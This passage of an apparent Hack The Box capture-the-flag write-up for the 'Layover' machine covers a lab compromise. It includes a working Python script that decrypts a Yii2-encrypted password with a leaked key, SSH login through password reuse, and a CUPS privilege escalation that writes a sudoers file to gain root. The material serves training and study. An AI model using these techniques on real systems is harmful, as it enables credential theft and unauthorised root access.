            'host' => $kv['mailRelayHost'] ?? 'mail.htbairways.htb',
            'port' => (int)($kv['mailRelayPort'] ?? 587),
            'user' => $kv['mailRelayUser'] ?? 'aporter',
            'password' => $password,
        ];
    }

    /**
     * Loyalty members due a statement. (Demo roster for the dev environment.)
     */
    private function members(): array
    {
        return [
            ['name' => 'Jordan Rivera', 'email' => 'j.rivera@example.htb', 'miles' => 42150],
            ['name' => 'Kwame Osei',    'email' => 'k.osei@example.htb',    'miles' => 18790],
            ['name' => 'Mei Tanaka',    'email' => 'm.tanaka@example.htb',  'miles' => 9630],
        ];
    }
}
```

This source code is essentially a blueprint handed directly to us: it confirms that the application itself pulls the `mailRelayPassword` value out of the `htbairways_settings` table, Base64-decodes it, and feeds it straight into Yii2's built-in `decryptByKey()` security helper together with the framework's global `securityKey` — the exact same key we already pulled from the `.env` file. In other words, we don't have to guess at the cryptographic design at all; the application's own code tells us precisely how to reverse it.

The application uses the **Yii2 Security component** to decrypt the stored mail relay password. First, it retrieves the encrypted value from the `htbairways_settings` database table and decodes it from Base64 using `base64_decode()`. It then obtains the application's `securityKey` from the Craft CMS configuration and passes both the decoded ciphertext and secret key to `decryptByKey()`. Internally, Yii2 uses HKDF-SHA256 to derive the required cryptographic keys and AES-128-CBC to decrypt the stored data. It also uses HMAC-SHA256 to verify the integrity and authenticity of the encrypted payload before proceeding with decryption.

Essentially, the database contains an encrypted version of the mail relay password rather than its original plaintext value. However, because the application has access to the corresponding `securityKey`, it can decrypt the stored credentials whenever they are needed. This means that obtaining both the encrypted password and the application's `securityKey` could allow us to recover the original mail relay credentials. This is particularly interesting from a penetration-testing perspective because sensitive application secrets, if exposed through configuration files or other means, can potentially compromise credentials protected by the application's encryption mechanism — in effect, the strength of the encryption algorithm itself becomes irrelevant once an attacker has obtained both halves of what is supposed to be a two-part secret (the stored ciphertext and the key used to unlock it).

Armed with a precise understanding of Yii2's `decryptByKey()` internals — HKDF-SHA256 key derivation, HMAC-SHA256 integrity verification, and AES-128-CBC decryption, all chained together in a specific, well-documented order — we reimplement the exact same process ourselves in Python so that we can perform the decryption offline, entirely independently of the live application.

Here's a Python script that will decrypt it using our key from .env:

```python
import base64, hashlib, hmac
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.padding import PKCS7

key = b"IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr"
data = base64.b64decode("u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=")

salt, mac, iv, ct = data[:16], data[16:80], data[80:96], data[96:]
enc = HKDF(hashes.SHA256(), 16, salt, None).derive(key)
auth = HKDF(hashes.SHA256(), 16, None, b"AuthorizationKey").derive(enc)

assert hmac.compare_digest(mac, hmac.new(auth, iv + ct, hashlib.sha256).hexdigest().encode())

d = Cipher(algorithms.AES(enc), modes.CBC(iv)).decryptor()
p = d.update(ct) + d.finalize()
u = PKCS7(128).unpadder()
print((u.update(p) + u.finalize()).decode())
```

Breaking down what this script actually does, step by step: it first slices the raw decoded blob into its four structural components, exactly matching Yii2's documented layout — a 16-byte random salt, a 64-byte HMAC-SHA256 authentication tag (stored in hex, hence 64 bytes rather than 32 raw bytes), a 16-byte AES initialization vector, and finally the actual ciphertext. It then runs the raw security key through HKDF-SHA256, seeded with that same salt, to derive a 16-byte AES-128 encryption key — this derivation step is what prevents the raw security key from ever being used directly as an AES key, adding a layer of key-separation. A second HKDF derivation, this time using the fixed info string `"AuthorizationKey"`, produces a separate key used purely for HMAC verification. Before trusting the ciphertext at all, the script recomputes the HMAC over the IV and ciphertext using this authentication key and compares it (via a constant-time comparison, `hmac.compare_digest`, to avoid timing side-channels) against the MAC value that was stored alongside the data — this is the integrity check that would cause decryption to fail loudly if the ciphertext had been tampered with or if we had the wrong key. Only once that check passes does the script proceed to decrypt the ciphertext with AES-128 in CBC mode using the derived encryption key and IV, and finally strip the PKCS7 padding to recover the original plaintext password.

Now let's run it:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/Layover]
└─$ python3 decrypt.py
Skyp0rt_Relay!26
```

There we have it!! The script successfully reverses the entire encryption chain and hands us the plaintext mail relay password, `Skyp0rt_Relay!26`, associated with the `aporter` account that we had already spotted as the `mailRelayUser` value in the settings table.

### Pivoting to the internal network and claiming the user flag

With a username (`aporter`) and a freshly decrypted password in hand, our next step is to figure out where this account can actually be used. Since the `.env` file showed the database running on `127.0.0.1`, it's reasonable to suspect that the web application server itself exposes further internal-only services that are not reachable from outside.

Now let's see if port 22 is open here. We use a quick, dependency-free TCP connect check from within our existing web-shell session to confirm SSH is listening locally, and at the same time enumerate the server's own network configuration to see what internal address space we're actually sitting in:

```shell
cmd> nc -zv localhost 22
Connection to localhost (127.0.0.1) 22 port [tcp/ssh] succeeded!
cmd> ip addr
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
12: eth1@if13: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000
    link/ether 00:16:3e:60:a3:1e brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 10.13.37.10/24 brd 10.13.37.255 scope global eth1
       valid_lft forever preferred_lft forever
    inet6 fe80::216:3eff:fe60:a31e/64 scope link 
       valid_lft forever preferred_lft forever
cmd> ls /home
aporter
```

This confirms several things at once: SSH is indeed listening on this host, the server sits on a distinct internal subnet (`10.13.37.0/24`, reachable at `10.13.37.10`) that is different from the wireless client address space we were using earlier, and — most importantly — a home directory for `aporter` actually exists on this box, confirming that the account is a real, interactive system user rather than just an application-level credential used solely for sending mail.

It's open!! Now let's try to login as aporter using the password that we've got! We go back to our original interactive terminal session on `airside-ws01` (which, thanks to the wireless connection we set up earlier, has routable access to this internal `10.13.37.0/24` segment) and attempt to SSH into the web server directly as `aporter`:

```shell
contractor@airside-ws01:/tmp$ ssh aporter@10.13.37.10
The authenticity of host '10.13.37.10 (10.13.37.10)' can't be established.
ED25519 key fingerprint is SHA256:3zC8PGwDfCgcR1KjYS3E5WmhpZlk+tdqTI47GLwTS1k.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.13.37.10' (ED25519) to the list of known hosts.
aporter@10.13.37.10's password: 
aporter@portal:~$
```

We're in! The password reuse between the mail relay configuration and the actual system account pays off, and we land a proper interactive shell as `aporter` on the host that identifies itself as `portal` — clearly the same application/database server we had only reached indirectly through the Craft CMS RCE up to this point, now accessed directly and far more reliably over SSH. And we've got the `user.txt`:

```shell
aporter@portal:~$ cat user.txt
594c4efeb7349aad5bc0c80f30202e59
```

This flag marks the successful completion of the user-level compromise: starting purely from a contractor-scoped workstation account, we worked through wireless network enumeration, passive traffic interception, web application exploitation, database and source-code analysis, and cryptographic reverse-engineering to arrive at full interactive access as a legitimate user on the internal portal server.

## Privilege Escalation to Root

With a stable foothold as `aporter`, our final objective is to escalate to the root account on the `portal` host. As always, the first step is to re-run local service enumeration from this new vantage point, since we now have a genuine shell rather than a restricted PoC pseudo-shell, and because local-only services that were invisible to us previously (bound only to loopback, for instance) may now be directly inspectable.

Enumerating, I runned nmap on the target and got this services. We make use of a copy of Nmap present on the box to scan the host's own loopback address, covering the first 1000 TCP ports:

```shell
aporter@portal:/tmp$ ./nmap -sT -Pn -p 1-1000 localhost
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-20 07:39 +0000
Unable to find nmap-services!  Resorting to /etc/services
Unable to find nmap-protocols!  Resorting to /etc/protocols
Parse error in protocols file /etc/protocols line 68
Warning: Hostname localhost resolves to 2 IPs. Using 127.0.0.1.
Nmap scan report for localhost (127.0.0.1)
Host is up (0.00048s latency).
Other addresses for localhost (not scanned): ::1
Not shown: 997 closed tcp ports (conn-refused)
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
631/tcp open  ipp

Nmap done: 1 IP address (1 host up) scanned in 0.08 seconds
```

Alongside the SSH and HTTP services we already knew about (the latter being the Craft CMS application itself, now visible locally on port 80), the scan reveals a third, previously hidden service on port 631.

Port **631** is commonly used by **IPP (Internet Printing Protocol)**, usually associated with CUPS (Common UNIX Printing System). CUPS is the standard printing subsystem found on most Linux distributions, and its administrative web interface and IPP listener traditionally bind to this port — often restricted to localhost specifically because of its history of local privilege-escalation issues, which immediately makes it worth a closer look.

So let's check it. We issue a simple HTTP request against the local CUPS listener to see what we're dealing with and, hopefully, to have it disclose its own version number:

```shell
aporter@portal:/tmp$ curl -sS http://127.0.0.1:631/
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01 Transitional//EN" "http://www.w3.org/TR/html4/loose.dtd">
<HTML>
<HEAD>
	<META HTTP-EQUIV="Content-Type" CONTENT="text/html; charset=utf-8">
	<TITLE>Not Found - CUPS v2.4.16</TITLE>
	<LINK REL="STYLESHEET" TYPE="text/css" HREF="/cups.css">
</HEAD>
<BODY>
<H1>Not Found</H1>
<P></P>
</BODY>
</HTML>
```

Even though the request itself resolves to a generic "Not Found" page, the `<TITLE>` tag conveniently leaks the exact running version in its error template: CUPS v2.4.16.

So it's v2.4.16, I research if there's a vulnerability for this and it has! It's CVE-2026-34990.

**CVE-2026-34990** is a local privilege escalation (LPE) vulnerability in OpenPrinting CUPS affecting versions 2.4.16 and earlier. It occurs when an unprivileged local user tricks the CUPS daemon (`cupsd`) into authenticating to an attacker-controlled localhost IPP service, exposing a reusable `Authorization: Local` authentication token. The attacker can reuse this token to access administrative CUPS endpoints, create a specially configured printer queue pointing to a `file:///` URI, and bypass normal file-device restrictions. By submitting a print job to that queue, the attacker can overwrite arbitrary root-owned files, potentially modifying the sudoers configuration and ultimately obtaining root privileges.

In essence, the vulnerability abuses the trust relationship CUPS places in requests that originate from `localhost`: because `cupsd` is willing to authenticate itself (and hand over a locally-scoped, reusable bearer-style token) to any IPP listener running on the loopback interface, a local attacker can stand up their own rogue "printer" service, wait for `cupsd` to connect to it and disclose that token, and then replay the token straight back against the daemon's own privileged administrative API. From there, the CUPS print-queue backend's normally-restricted device URI handling can be coerced into treating an ordinary local file as if it were a legitimate printer "device," which — combined with CUPS traditionally running print-filter and backend operations with root privileges — allows an attacker to overwrite arbitrary files owned by root, including sensitive files like `/etc/sudoers` or files under `/etc/sudoers.d/`, thereby granting themselves unrestricted `sudo` rights.

Here's the [PoC](https://github.com/predyy/CVE-2026-34990/) for this:

All we need to do is transfer it to the target and run it!! We execute the publicly available proof-of-concept script directly against the local CUPS instance:

```shell
aporter@portal:/tmp$ python3 poc.py
[*] CVE-2026-34990 | user=aporter | cupsd=127.0.0.1:631
[*] coercing cupsd → rogue server ...
[+] captured token: FCFA48376F27B0F15379A4010EC39031
[*] writing sudoers ...
[+] wrote /etc/sudoers.d/aporter-pwn
[+] ROOT: uid=0(root) gid=0(root) groups=0(root)
[*] run: sudo -i
```

The script's output traces the exploit chain exactly as described above, step by step: it stands up its rogue IPP server to coerce `cupsd` into connecting back to it, successfully captures the resulting `Authorization: Local` token (`FCFA48376F27B0F15379A4010EC39031`), uses that token to abuse the privileged CUPS print-queue machinery, and leverages the resulting arbitrary-file-write primitive to drop a brand-new sudoers drop-in file at `/etc/sudoers.d/aporter-pwn`, granting the `aporter` account full, passwordless root privileges via `sudo`.

All we need to do is to execute `sudo -i` and we're should be root. Now that the sudoers rule has been written, invoking an interactive root shell through `sudo` should succeed without even prompting for a password:

```shell
aporter@portal:/tmp$ sudo -i
root@portal:~# id
uid=0(root) gid=0(root) groups=0(root)
```

And it works!! We've successfully compromised Layover. The `id` output confirms unambiguously that we are now operating as `uid=0(root)`, completing full system compromise of the `portal` host.

And here's the root.txt:

```shell
root@portal:~# cat root.txt
0c7709dc3fa05f59f07835f9a14c892e
```

## Putting the Full Chain Together

Looking back at the engagement as a whole, Layover is best understood as a single, continuous chain in which each stage produces exactly the material needed to unlock the next, rather than as a series of unrelated vulnerabilities:

1. **Starting foothold** — Provided contractor credentials failed over SSH but succeeded over the box's Linux-based RDP service, landing us on the `airside-ws01` workstation as a low-privileged but `wireshark`-and-`netdev`-capable user, which was itself a strong hint about the intended direction of the attack.
2. **Wireless enumeration** — Investigating the host's two `mac80211_hwsim`-backed virtual wireless radios revealed an open, passwordless SSID (`HTB International WiFi`) tied to an airport passenger-WiFi captive portal, which in turn advertised an internal employee "Miles" portal.
3. **Traffic interception** — By associating one wireless interface to the network while placing the second into monitor mode on the correct channel, we passively captured another user's plaintext HTTP login to that Miles portal, recovering the credential pair `jenny:Fl1ghtDeck2026!`.
4. **Web application compromise** — Jenny's credentials worked both on the low-privilege Miles member portal and, thanks to credential reuse, on the separate Craft CMS `/admin` panel, whose disclosed version (5.9.8) was vulnerable to CVE-2026-31857, giving us remote code execution as `www-data` on the application server.
5. **Secret recovery via source and database analysis** — Enumerating the compromised web server exposed both the Craft `.env` file (containing the `CRAFT_SECURITY_KEY` and database credentials) and a custom `htbairways_settings` database table holding an encrypted SMTP relay password; reviewing the application's own `MilesController.php` told us exactly how that value had been encrypted using Yii2's HKDF/AES/HMAC scheme, which we reimplemented in Python to recover the plaintext password `Skyp0rt_Relay!26` for the `aporter` account.
6. **Lateral pivot and user flag** — The recovered credentials were valid for an actual SSH-enabled system account, `aporter`, directly reachable on the internal `10.13.37.0/24` network, giving us a stable shell and the `user.txt` flag.
7. **Privilege escalation and root flag** — Local enumeration as `aporter` uncovered a loopback-bound CUPS 2.4.16 service vulnerable to CVE-2026-34990; exploiting it coerced `cupsd` into leaking a reusable local authorization token, which was used to abuse CUPS's privileged print-queue handling to write a malicious sudoers rule and obtain unrestricted root access, yielding the final `root.txt` flag.

Each of these seven stages depended entirely on information or access gained in the one before it — the wireless foothold was useless without the captured credential, the captured credential was only valuable because of the CMS CVE and the subsequent credential reuse, and the entire privilege-escalation stage would have been unreachable without first pivoting onto the internal network as `aporter`. Taken together, they represent a realistic simulation of how a contracted penetration tester might move from a single starting credential, through network-layer reconnaissance and interception, into application-layer exploitation, and finally into full root-level compromise of a backend server — which is precisely the narrative Layover is designed to tell.
